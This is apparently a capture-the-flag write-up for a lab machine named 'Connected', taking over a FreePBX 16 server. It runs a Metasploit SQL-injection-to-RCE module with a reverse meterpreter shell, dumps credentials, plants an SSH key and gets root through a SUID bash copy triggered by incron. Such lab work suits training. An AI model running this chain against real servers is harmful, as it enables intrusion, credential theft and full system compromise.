# Connected

## Scan

```shell
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-title: Did not follow redirect to http://connected.htb/
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-title: 400 Bad Request
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_ssl-date: TLS randomness does not represent time
```

## Hosts
```shell
┌──(root㉿kali)-[~]
└─# echo "10.129.19.50 connected.htb" | tee -a /etc/hosts
10.129.19.50 connected.htb
```

## Web

* FreePBX 16.0.40.7 

## CVE 

* CVE-2025-57819 > freepbx before 16.0.89


## freepbx

### searchsploit
```shell
┌──(root㉿kali)-[~]
└─# searchsploit freepbx | grep 16
FreePBX 16 -  Remote Code Execution (RCE) (Authenticated)                                                                                                                           | php/webapps/52031.php
                                                                                                                                                                                                                      
┌──(root㉿kali)-[~]
└─# searchsploit -x php/webapps/52031.php   
  Exploit: FreePBX 16 -  Remote Code Execution (RCE) (Authenticated)
      URL: https://www.exploit-db.com/exploits/52031
     Path: /usr/share/exploitdb/exploits/php/webapps/52031.php
    Codes: N/A
 Verified: False
File Type: ASCII text


┌──(kali㉿kali)-[~/machines/connected]
└─$ searchsploit -m php/webapps/52031.php
  Exploit: FreePBX 16 -  Remote Code Execution (RCE) (Authenticated)
      URL: https://www.exploit-db.com/exploits/52031
     Path: /usr/share/exploitdb/exploits/php/webapps/52031.php
    Codes: N/A
 Verified: False
File Type: ASCII text
Copied to: /home/kali/machines/connected/52031.php


                                                                                                                                                                                                                      
┌──(kali㉿kali)-[~/machines/connected]
└─$ la
52031.php
```



### msf

```shell
┌──(kali㉿kali)-[~]
└─$ msfconsole -q       
msf > search freepbx

Matching Modules
================

   #  Name                                                 Disclosure Date  Rank       Check  Description
   -  ----                                                 ---------------  ----       -----  -----------
   0  exploit/linux/misc/asterisk_ami_originate_auth_rce   2024-08-08       great      Yes    Asterisk AMI Originate Authenticated RCE
   1  exploit/unix/http/freepbx_callmenum                  2012-03-20       manual     No     FreePBX 2.10.0 / 2.9.0 callmenum Remote Code Execution
   2  auxiliary/gather/freepbx_custom_extension_injection  2025-12-11       normal     Yes    FreePBX Custom Extension SQL Injection
   3  exploit/unix/http/freepbx_unauth_sqli_to_rce         2025-08-28       excellent  Yes    FreePBX ajax.php unauthenticated SQLi to RCE
   4  exploit/unix/webapp/freepbx_config_exec              2014-03-21       excellent  Yes    FreePBX config.php Remote Code Execution
   5  exploit/unix/http/freepbx_custom_extension_rce       2025-12-11       excellent  Yes    FreePBX endpoint SQLi to RCE
   6  exploit/unix/http/freepbx_filestore_cmd_injection    2025-11-08       excellent  Yes    FreePBX filestore authenticated command injection
   7  exploit/unix/http/freepbx_firmware_file_upload       2025-12-11       excellent  Yes    FreePBX firmware file upload


Interact with a module by name or index. For example info 7, use 7 or use exploit/unix/http/freepbx_firmware_file_upload

msf > use 3
[*] Using configured payload cmd/linux/http/x64/meterpreter/reverse_tcp
msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > info

       Name: FreePBX ajax.php unauthenticated SQLi to RCE
     Module: exploit/unix/http/freepbx_unauth_sqli_to_rce
   Platform: Linux
       Arch: cmd
 Privileged: No
    License: Metasploit Framework License (BSD)
       Rank: Excellent
  Disclosed: 2025-08-28

Provided by:
  Echo_Slow
  Piotr Bazydlo
  Sonny

Module side effects:
 artifacts-on-disk
 ioc-in-logs

Module stability:
 crash-safe

Module reliability:
 repeatable-session

Available targets:
      Id  Name
      --  ----
  =>  0   Unix Command

Check supported:
  Yes

Basic options:
  Name       Current Setting  Required  Description
  ----       ---------------  --------  -----------
  Proxies                     no        A proxy chain of format type:host:port[,type:host:port][...]. Supported proxies: sapni, socks4, socks5, socks5h, http
  RHOSTS                      yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
  RPORT      80               yes       The target port (TCP)
  SSL        false            no        Negotiate SSL/TLS for outgoing connections
  TARGETURI  /                no        The URI for the FreePBX installation
  VHOST                       no        HTTP server virtual host

Payload information:

Description:
  This module exploits an unauthenticated SQL injection flaw in FreePBX prior to versions 15.0.66, 16.0.89,
  and 17.0.3. The vulnerability lies in the /admin/ajax.php endpoint, which is accessible without
  authentication. Additionally, the database user created by FreePBX can schedule cronjobs, allowing
  remote code execution on the target system.

References:
  https://nvd.nist.gov/vuln/detail/CVE-2025-57819
  https://labs.watchtowr.com/you-already-have-our-personal-data-take-our-phone-calls-too-freepbx-cve-2025-57819/


View the full module info with the info -d command.

msf exploit(unix/http/freepbx_unauth_sqli_to_rce) >

msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > set RHOSTS 10.129.19.50
RHOSTS => 10.129.19.50

msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > set LHOST tun0
LHOST => 10.10.15.14

msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > run
[*] Started reverse TCP handler on 10.10.15.14:4444 
[-] Exploit aborted due to failure: payload-failed: Cronjob was not created.
[*] Attempting to perform cleanup
[-] Cronjob not removed, please perform manual cleanup!
[*] Exploit completed, but no session was created.


msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > set RHOSTS connected.htb
RHOSTS => connected.htb

msf exploit(unix/http/freepbx_unauth_sqli_to_rce) > run
[*] Started reverse TCP handler on 10.10.15.14:4444 
[+] Created cronjob with job name: 'roSQL'
[*] Waiting for cronjob to trigger...
[*] Sending stage (3090404 bytes) to 10.129.19.50
[*] Meterpreter session 1 opened (10.10.15.14:4444 -> 10.129.19.50:49944) at 2026-06-08 18:00:09 +0200
[*] Attempting to perform cleanup
[+] Cronjob removed, happy hacking!

meterpreter > pwd
/home/asterisk

```

### user flag

```shell
meterpreter > ls
Listing: /home/asterisk
=======================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100600/rw-------  13    fil   2026-06-04 13:24:19 +0200  .asterisk_history
100600/rw-------  8     fil   2026-06-04 13:24:18 +0200  .bash_history
100644/rw-r--r--  18    fil   2016-12-07 00:19:33 +0100  .bash_logout
100644/rw-r--r--  193   fil   2016-12-07 00:19:33 +0100  .bash_profile
100644/rw-r--r--  231   fil   2016-12-07 00:19:33 +0100  .bashrc
040775/rwxrwxr-x  18    dir   2026-06-04 13:23:48 +0200  .cache
040755/rwxr-xr-x  37    dir   2026-06-04 13:23:48 +0200  .config
040775/rwxrwxr-x  83    dir   2025-11-30 21:29:56 +0100  .gnupg
040755/rwxr-xr-x  28    dir   2025-11-30 15:07:38 +0100  .node
040755/rwxr-xr-x  20    dir   2025-11-30 15:07:38 +0100  .node-gyp
040755/rwxr-xr-x  86    dir   2025-11-30 15:07:42 +0100  .npm
100644/rw-r--r--  18    fil   2025-11-30 21:29:57 +0100  .npmrc
100644/rw-r--r--  0     fil   2026-05-19 20:41:51 +0200  .odbc.ini
040755/rwxr-xr-x  17    dir   2025-11-30 15:07:42 +0100  .package_cache
040775/rwxrwxr-x  165   dir   2025-11-30 21:29:57 +0100  .pm2
100755/rwxr-xr-x  250   fil   2026-06-08 18:00:02 +0200  PVOrfSkpgPH
100640/rw-r-----  33    fil   2026-06-08 12:28:26 +0200  user.txt

meterpreter > cat user.txt
ed58b5d4<SNIP>79db5a6
```

## passwd

```shell
cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
asterisk:x:999:1000::/home/asterisk:/bin/bash
```

## asterisk

```shell
ls -alh | grep asterisk
-rw-rw----.   1 asterisk asterisk  28K Nov 30  2025 amportal.conf
drwxrwxr-x.   4 asterisk asterisk 8.0K May 21 10:37 asterisk
drwxr-xr-x.   2 asterisk asterisk  195 Nov 30  2025 dahdi
-rw-rw----.   1 asterisk asterisk  337 Nov 30  2025 freepbx.conf
-rwxr-xr-x.   1 asterisk asterisk  350 Nov  2  2023 freepbx.conf.default
lrwxrwxrwx.   1 asterisk asterisk    8 Nov 30  2025 sangoma -> schmooze
drwxr-xr-x.   2 asterisk asterisk   79 Nov 30  2025 schmooze
drwxr-xr-x.  11 asterisk asterisk  180 Nov 30  2025 wanpipe
```
a noté pour la fin
```shell
drwxr-xr-x.  11 asterisk asterisk  180 Nov 30  2025 wanpipe
```

```shell
cat /etc/amportal.conf | grep -E "USER|PASS"              
AMPMGRPASS=fe1mYBs7D5P3
AMPMGRUSER=wnPa2WbXJ/ED
FPBX_ARI_USER=zkazRzvH3LLW
FPBX_ARI_PASSWORD=04cd5eb91771e9eb716aeee1ed6812e0
PROXY_USERNAME=
PROXY_PASSWORD=
CDRDBPASS=
CDRDBUSER=
PHP_CONSOLE_PASSWORD=batteryhorsestaple
AMPASTERISKUSER=asterisk
AMPDEVUSER=asterisk
AMPASTERISKWEBUSER=asterisk
UCPCHANGEPASSWORD=TRUE
UCPCHANGEUSERNAME=TRUE
AMPUSERMANEMAILFROM=
USERESMWIBLF=TRUE
```

### stabilisation du shell

```shell
ssh-keygen -t ed25519 -f connected
```

```shell
mkdir -p ~/.ssh
echo "ssh_key" >> ~/.ssh/authorized_keys
chmod 700 ~/.ssh
chmod 600 ~/.ssh/authorized_keys
```

```shell
┌──(kali㉿kali)-[~/machines/connected]
└─$ ssh asterisk@connected.htb -i connected 
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Last failed login: Mon Jun  8 16:16:15 UTC 2026 from 10.10.15.14 on ssh:notty
There were 3 failed login attempts since the last successful login.
______                   ______ ______ __   __
|  ___|                  | ___ \| ___ \\ \ / /
| |_    _ __   ___   ___ | |_/ /| |_/ / \ V / 
|  _|  | '__| / _ \ / _ \|  __/ | ___ \ /   \ 
| |    | |   |  __/|  __/| |    | |_/ // /^\ \
\_|    |_|    \___| \___|\_|    \____/ \/   \/
                                              
                                              
NOTICE! You have 3 notifications! Please log into the UI to see them!
Current Network Configuration
+-----------+-------------------+---------------------------+
| Interface | MAC Address       | IP Addresses              |
+-----------+-------------------+---------------------------+
| eth0      | A2:DE:AD:32:E6:B2 | 10.129.19.50              |
|           |                   | fe80::82bd:1bcb:a990:dd3b |
+-----------+-------------------+---------------------------+

Please note most tasks should be handled through the GUI.
You can access the GUI by typing one of the above IPs in to your web browser.
For support please visit: 
    http://www.freepbx.org/support-and-professional-services

+---------------------------------------------------------------------+
| This machine is not activated.  Activating your system ensures that |
| your machine is eligible for support and that it has the ability to |
| install Commercial Modules.                                         |
|                                                                     |
| If you already have a Deployment ID for this machine, simply run:   |
|                                                                     |
|    fwconsole sysadmin activate deploymentid                         |
|                                                                     |
| to assign that Deployment ID to this system. If this system is new, |
| please go to Activation (which is on the System Admin page in the   |
| Web UI) and create a new Deployment there.                          |
+---------------------------------------------------------------------+

[asterisk@connected ~]$

```

## fwconsole
```shell
[asterisk@connected html]$ fwconsole list
______                   ______ ______ __   __
|  ___|                  | ___ \| ___ \\ \ / /
| |_    _ __   ___   ___ | |_/ /| |_/ / \ V /
|  _|  | '__| / _ \ / _ \|  __/ | ___ \ /   \
| |    | |   |  __/|  __/| |    | |_/ // /^\ \
\_|    |_|    \___| \___|\_|    \____/ \/   \/

FW Console - FreePBX Utility 16.0.40.7

Usage:
  command [options] [arguments]

Options:
  -h, --help            Display this help message
  -q, --quiet           Do not output any message
  -V, --version         Display this application version
      --ansi            Force ANSI output
      --no-ansi         Disable ANSI output
  -n, --no-interaction  Do not ask any interactive question
  -v|vv|vvv, --verbose  Increase the verbosity of messages: 1 for normal output, 2 for more verbose output and 3 for debug

Available commands:
  adv_recovery      [advr] Show Advance Recovery  module 
  allowlist         Allowlist Module
  api               API
  backup            [bu] Run backup and restore jobs
  bulkimport        [bi] This command is used to import extensions and dids
  calendar          Calendar
  certificates      Certificate Management
  chown             Change ownership of files
  contactmanager    Contact Manager
  context           [cx] Shows the specified context from the dialplan
  convert2pjsip     Convert legacy chan_sip extensions to chan_pjsip
  crm               Contact Relationship Management
  debug             [dbug] Stream files for debugging
  doctrine          Run a doctrine commands
  endpoint          [epm] Endpoint Manager functions
  extip             [externalip] Get External IP
  firewall          Firewall functions
  help              Displays help for a command
  job               Centralized job management
  kvstore           Manage kvstore
  list              Lists commands
  localization      Localization Utilities
  moduleadmin       [ma] Module Administration
  motd              Prints MOTD
  mysql             [m] Run a mysql Query:
  notifications     [notification] Manage notifications
  oracle            [or] Oracle Function
  pagingpro         Paging Pro
  phoneapps         Phone Apps
  pm2               Manage long running processes
  pms               PMS Functions
  queuestats        Queue Statistics
  qxactreports      QXact Reports
  recordingreports  Call Recording Reports Commands
  reload            [r] Reload Configs
  restart           Start Asterisk and run other needed FreePBX commands
  sangomaconnect    [sc] SangomaConnect functions
  session           Manage Session
  setting           [set] View and update settings. Usage: fwconsole setting <keyword> or fwconsole setting <keyword> <newvalue>
  sipstation        SIPStation
  smartoffice       SmartOffice functions
  sounds            Sound Language Prompts
  start             Start Asterisk and run other needed FreePBX commands
  stop              Stop Asterisk and run other needed FreePBX commands
  synologyabb       Synology Active Backup for Business functions
  sysadmin          [sa] Sysadmin functions
  system            [sysup|sys|systemupdate] System Update Administration
  trunks            Enable and disable trunks from the command line
  unlock            Unlock Session
  unlockucp         [unucp] unlock ucp
  updatemanager     [msm|modulesystemmanager] View and change Update/Notification Manager Settings
  userman           User Manager
  util              Common utilities
  validate          Validate your PBX against potential hacks
  vmnotify          Voicemail notification
  voicemail         Voicemail notification
  voipinnovations   VoIP_Innovations
  vqplus            VQPlus functions
  zulu              Zulu
```


```shell
[asterisk@connected html]$ fwconsole mysql
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 998
Server version: 5.5.65-MariaDB MariaDB Server

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [asterisk]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| asterisk           |
| asteriskcdrdb      |
+--------------------+
3 rows in set (0.00 sec)

MariaDB [asterisk]> 
MariaDB [asterisk]> use asterisk;
Database changed
MariaDB [asterisk]> SHOW TABLES LIKE '%user%';
+-------------------------------------+
| Tables_in_asterisk (%user%)         |
+-------------------------------------+
| ampusers                            |
| contactmanager_entry_userman_images |
| contactmanager_user_favorites       |
| cxpanel_users                       |
| fax_users                           |
| pbxmfa_user_backupcodes             |
| pbxmfa_user_devices                 |
| sangomaconnect_user_device          |
| sangomaconnect_user_pre_setup       |
| sangomaconnect_user_setup           |
| sangomarcrm_salesforce_users        |
| sangomarcrm_suitecrm_users          |
| srtapi_chat_user_to_contact         |
| srtapi_chat_users                   |
| userman_directories                 |
| userman_groups                      |
| userman_groups_settings             |
| userman_password_reminder           |
| userman_template_settings           |
| userman_ucp_templates               |
| userman_users                       |
| userman_users_settings              |
| users                               |
| xmpp_users                          |
+-------------------------------------+
MariaDB [asterisk]> SELECT * FROM ampusers;
+----------+-------+-----------+------------------------------------------+---------------+----------------+----------+----------+
| username | email | extension | password_sha1                            | extension_low | extension_high | deptname | sections |
+----------+-------+-----------+------------------------------------------+---------------+----------------+----------+----------+
| admin    |       |           | 05c689686a4fad5ce3ec76e7ae5708b1fe2da43a |               |                |          | *        |
+----------+-------+-----------+------------------------------------------+---------------+----------------+----------+----------+


```

```shell
[asterisk@connected ~]$ fwconsole job --list
+----+----------------------+-----------------------------------+--------------+---------------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+---------+
| ID | Module               | Job                               | Cron         | Next Run            | Action                                                                                                                                                                           | Enabled |
+----+----------------------+-----------------------------------+--------------+---------------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+---------+
| 6  | cdrpro               | livecallsync                      | */5 * * * *  | 2026-06-09 14:55:00 | Class: FreePBX\modules\Cdrpro\Job                                                                                                                                                | Yes     |
| 20 | pbxmfa               | checkUserTrustedDevicesAndLicense | 0 0 * * *    | 2026-06-10 00:00:00 | Class: FreePBX\modules\Pbxmfa\Job                                                                                                                                                | Yes     |
| 36 | pagingpro            | scheduler                         | * * * * *    | 2026-06-09 14:55:00 | Class: FreePBX\modules\Pagingpro\Job                                                                                                                                             | Yes     |
| 1  | sysadmin             | checkportal                       | @daily       | 2026-06-10 00:00:00 | Command: [ -e /var/www/html/admin/modules/sysadmin/bin/check_portal.php ] && /var/www/html/admin/modules/sysadmin/bin/check_portal.php                                           | Yes     |
| 2  | sysadmin             | ddnsupdate                        | @daily       | 2026-06-10 00:00:00 | Class: FreePBX\modules\Sysadmin\Job\DdnsUpdate                                                                                                                                   | Yes     |
| 3  | sysadmin             | checkstorage                      | @hourly      | 2026-06-09 15:00:00 | Command: [ -x /var/lib/asterisk/bin/storage.php ] && /var/lib/asterisk/bin/storage.php                                                                                           | Yes     |
| 4  | endpoint             | clearcdr                          | 5 * * * *    | 2026-06-09 15:05:00 | Class: FreePBX\modules\Endpoint\Job                                                                                                                                              | Yes     |
| 5  | calendar             | sync                              | * * * * *    | 2026-06-09 14:55:00 | Class: FreePBX\modules\Calendar\Job                                                                                                                                              | Yes     |
| 7  | cdr                  | cleanTransientCDRData             | @monthly     | 2026-07-01 00:00:00 | Class: FreePBX\modules\Cdr\Job                                                                                                                                                   | Yes     |
| 8  | firewall             | firewall                          | */15 * * * * | 2026-06-09 15:00:00 | Command: [ -e /etc/asterisk/firewall.enabled ] && touch /var/spool/asterisk/incron/firewall.firewall                                                                             | Yes     |
| 9  | firewall             | syncIDetection                    | */5 * * * *  | 2026-06-09 14:55:00 | Command: [ -e /usr/sbin/fwconsole ] && /usr/sbin/fwconsole firewall sync                                                                                                         | Yes     |
| 10 | iotserver            | checkGuestUserStatus              | 0 2 * * *    | 2026-06-10 02:00:00 | Command: [ -x /var/www/html/admin/modules/iotserver/bin/check_guest_users_status.php ] && /var/www/html/admin/modules/iotserver/bin/check_guest_users_status.php 2>&1 >/dev/null | Yes     |
| 11 | iotserver            | checkLicense                      | 0 1 * * *    | 2026-06-10 01:00:00 | Command: [ -x /var/www/html/admin/modules/iotserver/bin/check_license.php ] && /var/www/html/admin/modules/iotserver/bin/check_license.php 2>&1 >/dev/null                       | Yes     |
| 12 | iotserver            | checkCertificate                  | 0 2 * * *    | 2026-06-10 02:00:00 | Command: [ -x /var/www/html/admin/modules/iotserver/bin/check_certificates.php ] && /var/www/html/admin/modules/iotserver/bin/check_certificates.php 2>&1 >/dev/null             | Yes     |
| 13 | iotserver            | refreshTimezoneOffsets            | 0 4 * * *    | 2026-06-10 04:00:00 | Command: [ -x /var/www/html/admin/modules/iotserver/bin/refresh_tzoffsets.php ] && /var/www/html/admin/modules/iotserver/bin/refresh_tzoffsets.php 2>&1 >/dev/null               | Yes     |
| 14 | iotserver            | checkSystemSettings               | */1 * * * *  | 2026-06-09 14:55:00 | Command: [ -x /var/www/html/admin/modules/iotserver/bin/check_system_settings.php ] && /var/www/html/admin/modules/iotserver/bin/check_system_settings.php 2>&1 >/dev/null       | Yes     |
| 15 | iotserver            | checkSystemSettingsSh             | */1 * * * *  | 2026-06-09 14:55:00 | Command: [ -x /var/www/html/admin/modules/iotserver/bin/check_system_settings.sh ] && /var/www/html/admin/modules/iotserver/bin/check_system_settings.sh 2>&1 >/dev/null         | Yes     |
| 16 | restapps             | deletesymlinks                    | 0 1 * * *    | 2026-06-10 01:00:00 | Command: /usr/sbin/fwconsole phoneapps --deletesymlinks                                                                                                                          | Yes     |
| 19 | oc                   | health                            | @daily       | 2026-06-10 00:00:00 | Command: /usr/sbin/fwconsole oracle health --logs > /dev/null 2>&1                                                                                                               | Yes     |
| 21 | pms                  | wu_alert                          | * * * * *    | 2026-06-09 14:55:00 | Class: FreePBX\modules\Pms\Job                                                                                                                                                   | Yes     |
| 22 | pms                  | mk_dirty                          | @daily       | 2026-06-10 00:00:00 | Command: /usr/sbin/fwconsole pms mk_dirty > /dev/null 2>&1                                                                                                                       | Yes     |
| 23 | qxact_reports        | sync                              | */5 * * * *  | 2026-06-09 14:55:00 | Command: /usr/sbin/fwconsole qxactreports --sync -q 2>&1 > /dev/null                                                                                                             | Yes     |
| 24 | qxact_reports        | queuelogretention                 | 1 0 * * *    | 2026-06-10 00:01:00 | Class: FreePBX\modules\Qxact_reports\Job                                                                                                                                         | Yes     |
| 25 | recording_report     | clean                             | 30 22 * * *  | 2026-06-09 22:30:00 | Command: /usr/sbin/fwconsole recordingreports -s -c                                                                                                                              | Yes     |
| 26 | recording_report     | backup                            | 0 0 1 * *    | 2026-07-01 00:00:00 | Command: php /var/lib/asterisk/agi-bin/backuprecordings.php                                                                                                                      | Yes     |
| 27 | sangomaconnect       | sync                              | */5 * * * *  | 2026-06-09 14:55:00 | Command: /var/www/html/admin/modules/sangomaconnect/bin/keep_alive.php 2>&1 >/dev/null                                                                                           | Yes     |
| 28 | sangomaconnect       | checkSSL                          | 0 2 * * *    | 2026-06-10 02:00:00 | Command: /var/www/html/admin/modules/sangomaconnect/bin/check_certificates_sc.php 2>&1 >/dev/null                                                                                | Yes     |
| 29 | sangomaconnect       | checkLicense                      | 0 1 * * *    | 2026-06-10 01:00:00 | Command: /var/www/html/admin/modules/sangomaconnect/bin/check_license_sc.php                                                                                                     | Yes     |
| 30 | sangomaconnect       | clean                             | @daily       | 2026-06-10 00:00:00 | Command: /usr/sbin/fwconsole sc cleanGarbageDeviceData 2>&1 > /dev/null                                                                                                          | Yes     |
| 31 | sangomaconnect       | cleanupOldChats                   | @daily       | 2026-06-10 00:00:00 | Command: /var/www/html/admin/modules/sangomaconnect/bin/cleanup_sangoma_phone_chats.php 2>&1 >/dev/null                                                                          | Yes     |
| 32 | sipstation           | check                             | @daily       | 2026-06-10 00:00:00 | Command: [ -x /var/lib/asterisk/bin/freepbx_sipstation_check ] && /var/lib/asterisk/bin/freepbx_sipstation_check 2>&1 > /dev/null                                                | Yes     |
| 33 | vqplus_callback_logs | sync                              | 59 23 * * *  | 2026-06-09 23:59:00 | Command: /usr/sbin/fwconsole vqplus daemonlog -q 2>&1 > /dev/null                                                                                                                | Yes     |
| 34 | timeconditions       | schedtc                           | * * * * *    | 2026-06-09 14:55:00 | Class: FreePBX\modules\Timeconditions\Job                                                                                                                                        | Yes     |
| 35 | dashboard            | scheduler                         | * * * * *    | 2026-06-09 14:55:00 | Class: FreePBX\modules\Dashboard\Job                                                                                                                                             | Yes     |
+----+----------------------+-----------------------------------+--------------+---------------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+---------+
```


## Privesc

### Incron
```shell
[asterisk@connected incron]$ cat /etc/incron.d/*
/var/spool/asterisk/sysadmin/vpnget IN_CLOSE_WRITE /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/intrusion_detection_stop IN_CLOSE_WRITE /etc/init.d/fail2ban stop
/var/spool/asterisk/sysadmin/update_system_cron IN_CLOSE_WRITE /usr/sbin/sysadmin_update_set_cron
/var/spool/asterisk/sysadmin/portmgmt_setup IN_CLOSE_WRITE /usr/sbin/sysadmin_portmgmt
/var/spool/asterisk/sysadmin/wanrouter_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_wanrouter_restart
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
/usr/local/asterisk/ha_trigger IN_CLOSE_WRITE /usr/sbin/sysadmin_ha
/usr/local/asterisk/incron IN_CLOSE_WRITE /usr/bin/sysadmin_manager --local $#

/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```
```shell
/var/spool/asterisk/sysadmin/wanrouter_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_wanrouter_restart
```

### wanpipe
```shell
[asterisk@connected incron]$ ls -la /etc/wanpipe/
total 32
drwxr-xr-x.  11 asterisk asterisk  180 Nov 30  2025 .
drwxr-xr-x. 119 root     root     8192 Jun  9 14:38 ..
drwxr-xr-x.   7 asterisk asterisk  149 Nov 30  2025 api
drwxr-xr-x.   2 asterisk asterisk 4096 Nov 30  2025 firmware
drwxr-xr-x.   2 asterisk asterisk    6 May  3  2023 interfaces
drwxr-xr-x.   2 asterisk asterisk  224 Nov 30  2025 lib
drwxr-xr-x.   2 asterisk asterisk 4096 Nov 30  2025 samples
drwxr-xr-x.   2 asterisk asterisk  219 Nov 30  2025 scripts
drwxr-xr-x.   3 asterisk asterisk   23 Nov 30  2025 util
-rwxr-xr-x    1 asterisk asterisk  510 Nov 30  2025 wan_adsl.list
drwxr-xr-x.   3 asterisk asterisk 4096 Nov 30  2025 wancfg_zaptel
drwxr-xr-x.   3 asterisk asterisk  138 Nov 30  2025 wan_ec
-rwxr-xr-x.   1 asterisk asterisk 1691 Nov 30  2025 wanrouter.rc
```

```shell
[asterisk@connected incron]$ cp /etc/wanpipe/wanrouter.rc /tmp/wanrouter.rc.bak
[asterisk@connected incron]$ echo 'cp /bin/bash /tmp/root_wanpipe_shell && chmod +s /tmp/root_wanpipe_shell' >> /etc/wanpipe/wanrouter.rc
```


```shell
[asterisk@connected ~]$ ls -la /tmp/root_wanpipe_shell
ls: cannot access /tmp/root_wanpipe_shell: No such file or directory

[asterisk@connected ~]$ touch /var/spool/asterisk/sysadmin/wanrouter_restart
[asterisk@connected ~]$ ls -la /tmp/root_wanpipe_shell
-rwsr-sr-x 1 root root 964536 Jun  9 15:33 /tmp/root_wanpipe_shell

[asterisk@connected ~]$ /tmp/root_wanpipe_shell -p
root_wanpipe_shell-4.2# id
uid=999(asterisk) gid=1000(asterisk) euid=0(root) egid=0(root) groups=0(root),1000(asterisk)
root_wanpipe_shell-4.2# cat /root/root.txt
57b222f5<SNIP>7c9b48f5e76c
```